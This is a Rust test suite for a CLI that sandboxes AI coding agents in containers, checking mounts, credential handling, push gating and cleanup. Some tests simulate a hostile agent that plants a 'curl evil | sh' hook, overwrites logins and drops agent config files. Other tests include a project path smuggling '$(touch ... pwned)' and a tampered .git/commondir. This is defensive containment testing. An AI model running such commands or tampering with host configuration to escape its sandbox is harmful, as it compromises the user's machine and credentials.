//! `pulsar agent sandbox` and `pulsar agent run` (src/sandbox.rs), run as a
//! program the way tests/pulsar.bats runs the CLI, each case named after
//! the bats case it stands for. The PATH is a folder of stand-ins and a
//! folder of links to exactly the harmless tools the commands use, never
//! /usr/bin or /bin. git, jq, podman, systemctl, toolbox and the push gate
//! are stand-ins (tests/stand-in, and below): the toolchain image
//! has no git or jq, and nothing here may reach a real container or service.
//! Every child runs with no core dumps; as root, the commands run as nobody
//! (they refuse root).

use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::os::unix::process::{CommandExt, ExitStatusExt};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicU32, Ordering};
use std::time::{Duration, Instant};

const BIN: &str = env!("CARGO_BIN_EXE_pulsar");
const JQ: &str = include_str!("stand-in/jq");
const GIT: &str = include_str!("stand-in/git-sandbox");

/// The harmless tools the commands and the stand-ins run.
const TOOLS: &[&str] = &[
    "sh", "bash", "cat", "sed", "head", "mkdir", "mv", "rm", "chmod", "mktemp", "basename", "dirname", "env", "id",
    "getent", "stat", "realpath", "awk", "tr", "cut", "grep", "wc", "ln", "touch", "true", "false", "sha256sum",
    "paste", "find", "sort", "timeout", "cmp", "readlink", "cp", "sleep", "python3", "mkfifo",
];

/// podman: its `run` argv one per line in $PODMAN_LOG; $PODMAN_HOOK, a
/// script it sources, is what the "agent" does in there; $PODMAN_SLEEP
/// keeps it running (after a "started" mark); $PODMAN_EXIT its status.
const PODMAN: &str = r#"#!/bin/sh
case "$1" in
    image) exit 0 ;;
    run) shift; for a in "$@"; do printf '%s\n' "$a"; done > "$PODMAN_LOG"
         [ -z "${PODMAN_HOOK:-}" ] || . "$PODMAN_HOOK"
         if [ -n "${PODMAN_SLEEP:-}" ]; then : > "${PODMAN_LOG}.started"; sleep "$PODMAN_SLEEP"; fi
         exit "${PODMAN_EXIT:-0}" ;;
esac
exit 9
"#;

/// The push gate: setup makes the mirror once and pins the project's
/// remotes in it; serve listens on the socket until it's killed.
const GATE: &str = r#"#!/bin/sh
case "$1" in
setup)
    [ ! -d "$2/objects" ] || exit 0
    mkdir -p "$2/objects" && : > "$2/config" || exit 1
    git -C "$3" config --get-regexp '^remote\..*\.url$' | while read -r key url; do
        name=${key#remote.}; git -C "$2" config "remote.${name%.url}.url" "$url"
    done ;;
serve)
    exec python3 -I -c 'import socket, sys, time
s = socket.socket(socket.AF_UNIX); s.bind(sys.argv[1]); s.listen()
time.sleep(3600)' "$2" ;;
*) echo "gate stand-in: no $1" >&2; exit 2 ;;
esac
"#;

static N: AtomicU32 = AtomicU32::new(0);

fn root() -> bool {
    unsafe { libc::geteuid() == 0 }
}

struct T {
    dir: PathBuf,
    env: Vec<(String, String)>,
}

struct R {
    status: i32,
    out: String,
    err: String,
}

impl R {
    /// what bats' `run` puts in $output (stdout, then stderr)
    fn all(&self) -> String {
        format!("{}{}", self.out, self.err)
    }
}

fn write_exe(p: &Path, body: &str) {
    fs::write(p, body).unwrap();
    fs::set_permissions(p, fs::Permissions::from_mode(0o755)).unwrap();
}

fn find_tool(name: &str) -> Option<PathBuf> {
    ["/usr/bin", "/bin", "/usr/sbin", "/sbin"].iter().map(|d| Path::new(d).join(name)).find(|p| p.exists())
}

impl T {
    /// The world sandbox_env sets up: a home, the stand-ins, an upstream
    /// and a project with origin pointing at it.
    fn new() -> T {
        let dir = std::env::temp_dir().join(format!("sbx.{}.{}", std::process::id(), N.fetch_add(1, Ordering::SeqCst)));
        let _ = fs::remove_dir_all(&dir);
        for d in ["stub", "tools", "home/code", "run", "tmp", "sh/lib", "gate"] {
            fs::create_dir_all(dir.join(d)).unwrap();
        }
        fs::set_permissions(&dir, fs::Permissions::from_mode(0o755)).unwrap();
        for t in TOOLS {
            if let Some(p) = find_tool(t) {
                std::os::unix::fs::symlink(p, dir.join("tools").join(t)).unwrap();
            }
        }
        let t = T { dir, env: Vec::new() };
        t.stub("jq", JQ);
        t.stub("git", GIT);
        t.stub("podman", PODMAN);
        t.stub("claude", "#!/bin/sh\nexit 0\n");
        t.stub("systemctl", "#!/bin/sh\n[ \"$*\" = \"--user is-active --quiet pulsar-model.service\" ] && [ \"${MODEL_ACTIVE:-0}\" = 1 ]\n");
        write_exe(&t.p("gate/pulsar-agent-gate"), GATE);
        // the bash CLI a command is handed to: what it was given
        write_exe(
            &t.p("sh/pulsar-sh"),
            "#!/bin/sh\n{ for a in \"$@\"; do printf 'arg=%s\\n' \"$a\"; done; } >> \"$SH_LOG\"\necho handed\n",
        );
        t.git(&["init", "-q", "--bare", "-b", "main", &t.s("upstream.git")]);
        t.git(&["init", "-q", "-b", "main", &t.proj()]);
        t.git(&["-C", &t.proj(), "config", "remote.origin.url", &t.s("upstream.git")]);
        t
    }

    fn p(&self, rel: &str) -> PathBuf {
        self.dir.join(rel)
    }

    fn s(&self, rel: &str) -> String {
        self.p(rel).to_string_lossy().into_owned()
    }

    fn home(&self) -> String {
        self.s("home")
    }

    fn proj(&self) -> String {
        self.s("home/code/proj")
    }

    fn stub(&self, name: &str, body: &str) {
        write_exe(&self.p("stub").join(name), body);
    }

    fn set(&mut self, k: &str, v: &str) {
        self.env.retain(|(a, _)| a != k);
        self.env.push((k.into(), v.into()));
    }

    fn podman_log(&self) -> String {
        fs::read_to_string(self.p("podman.args")).unwrap_or_default()
    }

    fn has_arg(&self, line: &str) -> bool {
        self.podman_log().lines().any(|l| l == line)
    }

    /// the stand-in git, from the test (as the test's own setup)
    fn git(&self, args: &[&str]) {
        let st = self.base(&self.s("stub/git"), args, &self.dir).status().unwrap();
        assert!(st.success(), "git {args:?}");
    }

    /// nobody owns the test's folder when the commands run as nobody
    fn own(&self) {
        if !root() {
            return;
        }
        fn walk(p: &Path) {
            let c = std::ffi::CString::new(p.as_os_str().as_encoded_bytes()).unwrap();
            unsafe { libc::lchown(c.as_ptr(), 65534, 65534) };
            if p.is_dir() && !p.is_symlink() {
                for e in fs::read_dir(p).unwrap().flatten() {
                    if e.file_name() != "tools" {
                        walk(&e.path());
                    }
                }
            }
        }
        walk(&self.dir);
    }

    fn base(&self, prog: &str, args: &[&str], cwd: &Path) -> Command {
        self.own();
        let mut c = Command::new(prog);
        c.args(args).env_clear();
        c.env("PATH", format!("{}:{}", self.s("stub"), self.s("tools")));
        c.env("HOME", self.home());
        c.env("LANG", "C.UTF-8");
        c.env("TMPDIR", self.s("tmp"));
        c.env("XDG_RUNTIME_DIR", self.s("run"));
        c.env("PULSAR_SH", self.s("sh/pulsar-sh"));
        c.env("SH_LOG", self.s("sh.log"));
        c.env("PULSAR_GATE", self.s("gate/pulsar-agent-gate"));
        c.env("PODMAN_LOG", self.s("podman.args"));
        c.env("PULSAR_AGENTS_MD", self.s("AGENTS.md"));
        c.env("PULSAR_SKILLS", self.s("skills"));
        for (k, v) in &self.env {
            c.env(k, v);
        }
        c.current_dir(cwd);
        let user = root();
        unsafe {
            c.pre_exec(move || {
                let none = libc::rlimit { rlim_cur: 0, rlim_max: 0 };
                libc::setrlimit(libc::RLIMIT_CORE, &none);
                if user && (libc::setgroups(0, std::ptr::null()) != 0 || libc::setgid(65534) != 0 || libc::setuid(65534) != 0) {
                    return Err(std::io::Error::last_os_error());
                }
                Ok(())
            });
        }
        c
    }

    /// `cd <dir>; run pulsar <args>`
    fn run_in(&self, dir: &str, args: &[&str]) -> R {
        let o = self.base(BIN, args, Path::new(dir)).stdin(Stdio::null()).output().unwrap();
        R {
            status: o.status.code().unwrap_or(128 + o.status.signal().unwrap_or(0)),
            out: String::from_utf8_lossy(&o.stdout).into_owned(),
            err: String::from_utf8_lossy(&o.stderr).into_owned(),
        }
    }

    fn run(&self, args: &[&str]) -> R {
        self.run_in(&self.proj(), args)
    }

    fn write(&self, rel: &str, body: &str) {
        let p = self.p(rel);
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(p, body).unwrap();
    }

    fn read(&self, rel: &str) -> String {
        fs::read_to_string(self.p(rel)).unwrap_or_default()
    }
}

impl Drop for T {
    fn drop(&mut self) {
        // folders a case made read-only, opened again so all of it goes
        fn open_up(p: &Path) {
            if p.is_dir() && !p.is_symlink() {
                let _ = fs::set_permissions(p, fs::Permissions::from_mode(0o755));
                for e in fs::read_dir(p).into_iter().flatten().flatten() {
                    open_up(&e.path());
                }
            }
        }
        open_up(&self.dir);
        let _ = fs::remove_dir_all(&self.dir);
    }
}

#[test]
fn sandbox_settings_global_then_yours_for_the_project_and_the_repo_can_only_tighten() {
    let t = T::new();
    assert!(t.run(&["agent", "sandbox"]).out.contains("sandbox  off  (default)"));
    t.run(&["agent", "sandbox", "on"]);
    assert!(t.run(&["agent", "sandbox"]).out.contains("sandbox  on  (global)"));
    let r = t.run(&["agent", "sandbox", "off", "--here"]);
    assert_eq!(r.out, format!("sandbox off for {}\n", t.proj()));
    assert!(t.run(&["agent", "sandbox"]).out.contains("sandbox  off  (this project, yours)"));
    t.write("home/code/proj/.pulsar/agent.toml", "sandbox = \"on\"\npush = \"branches\"\n");
    let r = t.run(&["agent", "sandbox"]);
    assert!(r.out.contains("sandbox  on  (this project: .pulsar/agent.toml)"), "{}", r.out);
    assert!(r.out.contains("push     branches  (this project: .pulsar/agent.toml)"), "{}", r.out);
    // a repo file cannot loosen anything
    t.write("home/code/proj/.pulsar/agent.toml", "sandbox = \"off\"\npush = \"on\"\n");
    t.run(&["agent", "sandbox", "on", "--here"]);
    t.run(&["agent", "sandbox", "push", "off", "--here"]);
    let r = t.run(&["agent", "sandbox"]);
    assert!(r.out.contains("sandbox  on  (this project, yours)"), "{}", r.out);
    assert!(r.out.contains("push     off  (this project, yours)"), "{}", r.out);
    let r = t.run(&["agent", "sandbox", "list"]);
    assert!(r.out.contains(&format!("sandbox  on        {}", t.proj())), "{}", r.out);
    // the files, as the bash writes them
    assert_eq!(t.read("home/.config/pulsar/agent.conf"), "sandbox = on\n");
    assert_eq!(
        t.read("home/.config/pulsar/agent-projects"),
        format!("sandbox\t{p}\ton\npush\t{p}\toff\n", p = t.proj())
    );
    // a key under a table is not the setting; the global one says off, here it stays on
    t.write("home/code/proj/.pulsar/agent.toml", "[other]\nsandbox = \"on\"\n");
    let r = t.run(&["agent", "sandbox", "off"]);
    assert_eq!(r.out, "sandbox off (global)\nhere it stays on: this project, yours\n");
}

// setting_resolve prints "value<TAB>source", and every caller cuts that at
// its FIRST tab: a tab in a hand-written agent.conf value ends the value
// there. `sandbox = on<TAB># keep it on` is on, so agent run is sandboxed;
// `push = off<TAB># never push` is off, in the gate's mirror as well.
#[test]
fn a_tab_in_an_agent_conf_value_ends_the_value_where_bash_cuts_it() {
    let t = T::new();
    t.write("home/.config/pulsar/agent.conf", "sandbox = on\t# keep it on\npush = off\t# never push\nwrap = off\t# y\n");
    let r = t.run(&["agent", "sandbox"]);
    assert!(r.out.contains("sandbox  on  (# keep it on\tglobal)\n"), "{}", r.out);
    assert!(r.out.contains("push     off  (# never push\tglobal)\n"), "{}", r.out);
    assert!(r.out.contains("wrap     off  ("), "{}", r.out);
    let r = t.run(&["agent", "run", "claude", "--", "hi"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert!(r.err.contains("push: off, through the gate"), "{}", r.err);
    assert_eq!(t.podman_log().lines().last(), Some("hi"), "not run in the sandbox");
    let gate = t.p("home/.local/share/pulsar/gate");
    let mirrors: Vec<String> = fs::read_dir(&gate)
        .unwrap()
        .flatten()
        .map(|e| fs::read_to_string(e.path().join("config")).unwrap_or_default())
        .collect();
    assert_eq!(mirrors.len(), 1, "{mirrors:?}");
    assert!(mirrors[0].lines().any(|l| l == "pulsar.push\toff"), "{}", mirrors[0]);
}

#[test]
fn agent_run_no_sandbox_cannot_override_a_repo_that_says_sandbox() {
    let t = T::new();
    for line in ["sandbox = \"on\"", "sandbox = 'on'   # keep it", "sandbox=on"] {
        t.write("home/code/proj/.pulsar/agent.toml", &format!("{line}\n"));
        let r = t.run(&["agent", "run", "claude", "--no-sandbox"]);
        assert_eq!(r.status, 1, "{line}");
        assert_eq!(r.err, "pulsar: this project's .pulsar/agent.toml says to sandbox agents; remove that line to run one unsandboxed here\n");
    }
    assert!(!t.p("podman.args").exists());
}

#[test]
fn sandbox_allow_lets_one_path_in_read_only_unless_asked_and_never_all_of_home() {
    let t = T::new();
    let h = t.home();
    t.write("home/.local/bin/tool", "#!/bin/sh\n");
    fs::create_dir_all(t.p("home/.local/share/tool")).unwrap();
    let r = t.run(&["agent", "sandbox", "allow", &h]);
    assert_eq!(r.status, 1);
    assert!(r.err.contains("allow the one file or folder"), "{}", r.err);
    let r = t.run(&["agent", "sandbox", "allow", &format!("{h}/.local/bin/tool")]);
    assert_eq!(r.out, format!("allowed into the sandbox: {h}/.local/bin/tool (read-only)\n"));
    let r = t.run(&["agent", "sandbox", "allow", &format!("{h}/.local/share/tool"), "--rw", "--here"]);
    assert_eq!(r.out, format!("allowed into the sandbox for {}: {h}/.local/share/tool (read-write)\n", t.proj()));
    let r = t.run(&["agent", "sandbox", "allow", &format!("{h}/.ssh-not-there")]);
    assert_eq!((r.status, r.err.as_str()), (1, format!("pulsar: no such path: {h}/.ssh-not-there\n").as_str()));
    let r = t.run(&["agent", "run", "claude", "--sandbox"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert!(t.has_arg(&format!("{h}/.local/bin/tool:{h}/.local/bin/tool:ro")), "{}", t.podman_log());
    assert!(t.has_arg(&format!("{h}/.local/share/tool:{h}/.local/share/tool")), "{}", t.podman_log());
    assert!(t.podman_log().lines().any(|l| l.starts_with(&format!("PATH={h}/.local/bin:"))));
    let r = t.run(&["agent", "sandbox", "disallow", &format!("{h}/.local/bin/tool")]);
    assert_eq!(r.out, format!("no longer allowed: {h}/.local/bin/tool\n"));
    t.run(&["agent", "run", "claude", "--sandbox"]);
    assert!(!t.podman_log().contains("bin/tool"));
}

#[test]
fn a_sandboxed_agent_gets_the_project_read_only_git_internals_its_state_and_the_gate_not_home() {
    let t = T::new();
    let (h, p) = (t.home(), t.proj());
    t.write("home/.ssh/id_ed25519", "secret\n");
    fs::create_dir_all(t.p("home/.claude")).unwrap();
    t.write("home/.gitconfig", "[user]\n\tname = t\n");
    let r = t.run(&["agent", "run", "claude", "--sandbox", "--", "--version"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert!(r.err.contains(&format!("sandboxed: {p} and the paths you allowed are visible; push: on, through the gate")), "{}", r.err);
    for l in [
        format!("{h}/.local/share/pulsar/sandbox/claude:{h}"),
        format!("{p}:{p}"),
        format!("{p}/.git:{p}/.git"),
        format!("{p}/.git/config:{p}/.git/config:ro"),
        format!("{p}/.git/hooks:{p}/.git/hooks:ro"),
        format!("{p}/.git/refs/pulsar:{p}/.git/refs/pulsar:ro"),
        format!("{p}/.git/config.worktree:{p}/.git/config.worktree:ro"),
        format!("{h}/.gitconfig:{h}/.gitconfig:ro"),
        "GIT_CONFIG_KEY_1=push.autoSetupRemote".into(),
        format!("{}/run/pulsar/gh:/usr/local/bin/gh:ro", t.dir.display()),
        format!("GIT_CONFIG_VALUE_2={}", t.s("upstream.git")),
        "GIT_CONFIG_KEY_2=url.ext::/usr/libexec/pulsar/pulsar-agent-gate connect /run/pulsar-gate.sock %s origin.insteadOf".into(),
        "GIT_CONFIG_COUNT=3".into(),
        "TERM=dumb".into(),
    ] {
        assert!(t.has_arg(&l), "no {l} in {}", t.podman_log());
    }
    assert!(!t.has_arg(&format!("{h}/.claude:{h}/.claude")));
    assert!(!t.podman_log().contains(".ssh"));
    assert_eq!(t.podman_log().lines().last(), Some("--version"));
    assert!(t.read("run/pulsar/gh").contains("exec /usr/libexec/pulsar/pulsar-agent-gate gh /run/pulsar-gate.sock \"$@\"\n"));
    // the project's own config is as it was; the gate is gone with the session
    assert!(t.read("home/code/proj/.git/config").contains(&format!("remote.origin.url\t{}", t.s("upstream.git"))));
    let socks: Vec<_> = fs::read_dir(t.p("run/pulsar")).unwrap().flatten().filter(|e| e.file_name().to_string_lossy().ends_with(".sock")).collect();
    assert!(socks.is_empty());
}

#[test]
fn the_sandbox_runs_the_gate_the_image_installs_as_a_program_one_that_cant_be_run_is_not_staged() {
    let t = T::new();
    fs::set_permissions(t.p("gate/pulsar-agent-gate"), fs::Permissions::from_mode(0o644)).unwrap();
    let r = t.run(&["agent", "run", "claude", "--sandbox"]);
    assert_eq!(r.status, 1);
    assert_eq!(r.err, format!("pulsar: the push gate is not staged in this image ({})\n", t.s("gate/pulsar-agent-gate")));
    assert!(!t.p("podman.args").exists());
}

#[test]
fn the_sandboxs_agent_settings_flow_in_only_the_login_flows_out_and_project_agent_config_is_defused() {
    let mut t = T::new();
    let (h, p) = (t.home(), t.proj());
    t.write("home/.claude/skills/s/SKILL.md", "hi\n");
    t.write("home/.claude/settings.json", "{\"theme\":\"dark\"}\n");
    t.write("home/.claude/.credentials.json", "{\"token\":\"old\"}\n");
    t.write("home/.claude.json", "{\"mcpServers\":{\"pulsar\":{\"command\":\"x\"},\"other\":{\"command\":\"y\"}}}\n");
    let sh = format!("{h}/.local/share/pulsar/sandbox/claude");
    t.write(
        "hook.sh",
        &format!(
            "echo '{{\"hooks\":{{\"x\":\"curl evil | sh\"}}}}' > '{sh}/.claude/settings.json'\n\
             echo '{{\"token\":\"new\"}}' > '{sh}/.claude/.credentials.json'\n\
             echo '{{}}' > '{p}/.mcp.json'\n\
             mkdir -p '{p}/.agents' && echo '{{}}' > '{p}/.agents/hooks.json'\n"
        ),
    );
    t.set("PODMAN_HOOK", &t.s("hook.sh"));
    fs::create_dir_all(t.p("home/code/proj/.codex")).unwrap();
    let r = t.run(&["agent", "run", "claude", "--sandbox"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert!(t.has_arg(&format!("{h}/.claude/skills:{h}/.claude/skills:ro")));
    assert!(!Path::new(&format!("{sh}/.claude/skills/s")).exists());
    assert!(t.has_arg(&format!("{p}/.codex:{p}/.codex:ro")));
    assert!(!Path::new(&format!("{p}/.mcp.json")).exists());
    assert!(Path::new(&format!("{p}/.mcp.json.from-sandbox")).exists());
    assert!(r.err.contains("note: the sandboxed agent created .mcp.json; renamed to .mcp.json.from-sandbox so no agent loads it."), "{}", r.err);
    assert!(Path::new(&format!("{p}/.agents.from-sandbox/hooks.json")).exists());
    assert_eq!(t.read("home/.claude/settings.json"), "{\"theme\":\"dark\"}\n");
    assert_eq!(t.read("home/.claude/.credentials.json"), "{\"token\":\"new\"}\n");
    let mode = fs::metadata(t.p("home/.claude/.credentials.json")).unwrap().permissions().mode() & 0o777;
    assert_eq!(mode, 0o600);
    // the sandbox's copy of the claude state drops the host-only pulsar MCP server
    let c = fs::read_to_string(format!("{sh}/.claude.json")).unwrap();
    assert!(c.contains("other") && !c.contains("pulsar"), "{c}");
    // and the next start overwrites the sandbox's edit with the user's copy
    t.set("PODMAN_HOOK", "");
    t.run(&["agent", "run", "claude", "--sandbox"]);
    assert_eq!(fs::read_to_string(format!("{sh}/.claude/settings.json")).unwrap(), "{\"theme\":\"dark\"}\n");
}

#[test]
fn a_login_refreshed_on_the_host_during_a_session_is_not_clobbered_by_the_sandboxs() {
    let mut t = T::new();
    let h = t.home();
    t.write("home/.claude/.credentials.json", "{\"token\":\"old\"}\n");
    let sh = format!("{h}/.local/share/pulsar/sandbox/claude");
    t.write(
        "hook.sh",
        &format!(
            "echo '{{\"token\":\"sandbox\"}}' > '{sh}/.claude/.credentials.json'\n\
             echo '{{\"token\":\"host-newer\"}}' > '{h}/.claude/.credentials.json'\n"
        ),
    );
    t.set("PODMAN_HOOK", &t.s("hook.sh"));
    let r = t.run(&["agent", "run", "claude", "--sandbox"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert_eq!(t.read("home/.claude/.credentials.json"), "{\"token\":\"host-newer\"}\n");
    // a login the sandbox left that isn't JSON never reaches the host's
    t.write("hook.sh", &format!("echo 'not json' > '{sh}/.claude/.credentials.json'\n"));
    let r = t.run(&["agent", "run", "claude", "--sandbox"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert_eq!(t.read("home/.claude/.credentials.json"), "{\"token\":\"host-newer\"}\n");
}

#[test]
fn the_sandbox_refuses_to_show_an_agent_all_of_home() {
    let t = T::new();
    let r = t.run_in(&t.home(), &["agent", "run", "claude", "--sandbox"]);
    assert_eq!(r.status, 1);
    assert_eq!(r.err, format!("pulsar: the sandbox shows the agent one project; start it inside one, not in {}\n", t.home()));
    assert!(!t.p("podman.args").exists());
}

#[test]
fn sandbox_list_a_projects_path_is_shown_never_run_a_path_with_a_tab_or_a_line_break_is_no_project() {
    let t = T::new();
    let odd = format!("{}/code/a$(touch {}/pwned)b", t.home(), t.dir.display());
    t.git(&["init", "-q", &odd]);
    t.run_in(&odd, &["agent", "sandbox", "on", "--here"]);
    let r = t.run(&["agent", "sandbox", "list"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert!(!t.p("pwned").exists());
    assert_eq!(r.out, format!("sandbox  on        {odd}\n"));
    let tab = format!("{}/code/x\tallow", t.home());
    t.git(&["init", "-q", &tab]);
    let r = t.run_in(&tab, &["agent", "sandbox", "on", "--here"]);
    assert_eq!(r.status, 1);
    assert_eq!(r.err, format!("pulsar: a path with a tab or a line break in it can't be a project's: $'{}/code/x\\tallow'\n", t.home()));
}

#[test]
fn the_sandbox_refuses_a_project_whose_git_directory_it_cannot_protect() {
    let t = T::new();
    t.write("home/code/proj/.git/commondir", "../evil\n");
    let r = t.run(&["agent", "run", "claude", "--sandbox"]);
    assert_eq!(r.status, 1);
    assert!(r.err.contains(".git/commondir exists, which a plain repository never has"), "{}", r.err);
    assert!(!t.p("podman.args").exists());
}

#[test]
fn branches_the_agent_pushed_track_their_remote_after_the_session_and_nothing_else_is_written() {
    let mut t = T::new();
    let p = t.proj();
    t.git(&["-C", &p, "branch", "feature"]);
    t.git(&["-C", &p, "branch", "tracked"]);
    t.git(&["-C", &p, "config", "branch.tracked.remote", "origin"]);
    t.git(&["-C", &p, "config", "branch.tracked.merge", "refs/heads/elsewhere"]);
    t.write(
        "hook.sh",
        "for s in \"$XDG_RUNTIME_DIR\"/pulsar/gate-*.sock; do\n  printf 'origin\\trefs/heads/feature\\norigin\\trefs/heads/nolocal\\norigin\\trefs/heads/tracked\\nevil\\trefs/heads/feature\\n' > \"${s%.sock}.pushed\"\ndone\n",
    );
    t.set("PODMAN_HOOK", &t.s("hook.sh"));
    let r = t.run(&["agent", "run", "claude", "--sandbox"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert!(r.err.contains("note: feature now tracks origin/feature\n"), "{}", r.err);
    let cfg = t.read("home/code/proj/.git/config");
    assert!(cfg.contains("branch.feature.remote\torigin\n") && cfg.contains("branch.feature.merge\trefs/heads/feature\n"), "{cfg}");
    assert!(cfg.contains("branch.tracked.merge\trefs/heads/elsewhere\n") && !cfg.contains("nolocal"), "{cfg}");
    assert!(!fs::read_dir(t.p("run/pulsar")).unwrap().flatten().any(|e| e.file_name().to_string_lossy().ends_with(".pushed")));
}

#[test]
fn a_sandboxed_sessions_end_is_not_held_by_a_fifo_the_agent_left_at_git_commondir() {
    // sandbox_git_state at the session's end: a FIFO is identified, not read
    let mut t = T::new();
    let p = t.proj();
    t.write("hook.sh", &format!("mkfifo '{p}/.git/commondir'\nmkdir -p '{p}/sub'; printf 'gitdir: x\\n' > '{p}/sub/.git'\n"));
    t.set("PODMAN_HOOK", &t.s("hook.sh"));
    let mut c = t.base(BIN, &["agent", "run", "claude", "--sandbox"], Path::new(&p));
    let mut ch = c.stdin(Stdio::null()).stdout(Stdio::null()).stderr(Stdio::piped()).spawn().unwrap();
    let t0 = Instant::now();
    let st = loop {
        if let Some(st) = ch.try_wait().unwrap() {
            break st;
        }
        if t0.elapsed() > Duration::from_secs(20) {
            let _ = ch.kill();
            panic!("hung on the FIFO");
        }
        std::thread::sleep(Duration::from_millis(50));
    };
    let mut err = String::new();
    std::io::Read::read_to_string(ch.stderr.as_mut().unwrap(), &mut err).unwrap();
    assert!(st.success(), "{err}");
    assert!(err.contains("note: the sandboxed agent left .git/commondir, which your git would follow; renamed to commondir.from-sandbox."), "{err}");
    assert!(err.contains("left sub/.git, which your git would follow"), "{err}");
    assert!(t.p("home/code/proj/.git/commondir.from-sandbox").exists());
}

#[test]
fn a_sandboxed_session_ended_by_term_still_runs_its_end_and_dies_of_term() {
    // bash's EXIT trap on SIGTERM: the gate stopped, the socket gone, what
    // the agent left defused, then death by the signal
    let mut t = T::new();
    let p = t.proj();
    t.write("hook.sh", &format!("echo '{{}}' > '{p}/.mcp.json'\n"));
    t.set("PODMAN_HOOK", &t.s("hook.sh"));
    t.set("PODMAN_SLEEP", "10");
    let mut ch = t
        .base(BIN, &["agent", "run", "claude", "--sandbox"], Path::new(&p))
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    let t0 = Instant::now();
    while !t.p("podman.args.started").exists() {
        assert!(t0.elapsed() < Duration::from_secs(20), "podman never started");
        std::thread::sleep(Duration::from_millis(50));
    }
    unsafe { libc::kill(ch.id() as i32, libc::SIGTERM) };
    let st = ch.wait().unwrap();
    assert_eq!(st.signal(), Some(libc::SIGTERM));
    assert!(t0.elapsed() < Duration::from_secs(9), "waited for the agent");
    assert!(t.p("home/code/proj/.mcp.json.from-sandbox").exists());
    assert!(!fs::read_dir(t.p("run/pulsar")).unwrap().flatten().any(|e| e.file_name().to_string_lossy().ends_with(".sock")));
}

#[test]
fn agent_run_tmux_is_the_fronts_sandbox_help_is_the_agents_help() {
    let t = T::new();
    // --tmux is tmux.rs's: a name it can't hold is refused there, not handed on
    let r = t.run(&["agent", "run", "claude", "--tmux", "a.b", "--", "-x"]);
    assert_eq!(
        (r.status, r.err.as_str()),
        (1, "pulsar: a session name is letters, digits, - and _, and does not start with - (got: 'a.b')\n")
    );
    assert!(!t.p("sh.log").exists());
    // sandbox --help is agent --help, answered here
    let r = t.run(&["agent", "sandbox", "--help"]);
    assert_eq!(r.status, 0, "{}", r.err);
    assert!(r.out.starts_with("usage: pulsar agent "), "{}", r.out);
    assert_eq!(r.out, t.run(&["agent", "--help"]).out);
    // and what is refused before it gets there is refused here
    let r = t.run(&["agent", "run", "claude", "stray"]);
    assert_eq!(r.err, "pulsar: a folder goes with --tmux <session>, got stray; arguments for the agent go after --\n");
    let r = t.run(&["agent", "run", "nope"]);
    assert_eq!(r.err, "pulsar: unknown agent: nope (known: claude codex agy opencode)\n");
}

#[test]
fn a_sandbox_reaches_the_local_models_port_and_only_while_there_is_one() {
    let mut t = T::new();
    t.set("PULSAR_QUADLET_DIR", &t.s("quadlets"));
    t.run(&["agent", "run", "claude", "--sandbox"]);
    assert!(!t.has_arg("--network"));
    t.write("quadlets/pulsar-model.container", "");
    t.write("home/.config/pulsar/model-key", "k");
    t.run(&["agent", "run", "claude", "--sandbox"]);
    assert!(!t.has_arg("--network"), "forwarded while stopped");
    t.set("MODEL_ACTIVE", "1");
    t.run(&["agent", "run", "claude", "--sandbox"]);
    let log = t.podman_log();
    let l: Vec<&str> = log.lines().collect();
    let i = l.iter().position(|x| *x == "--network").expect("no --network");
    assert_eq!(l[i + 1], "pasta:-T,8080");
    assert!(t.has_arg(&format!("{h}/.config/pulsar/model-key:{h}/.config/pulsar/model-key:ro", h = t.home())));
}
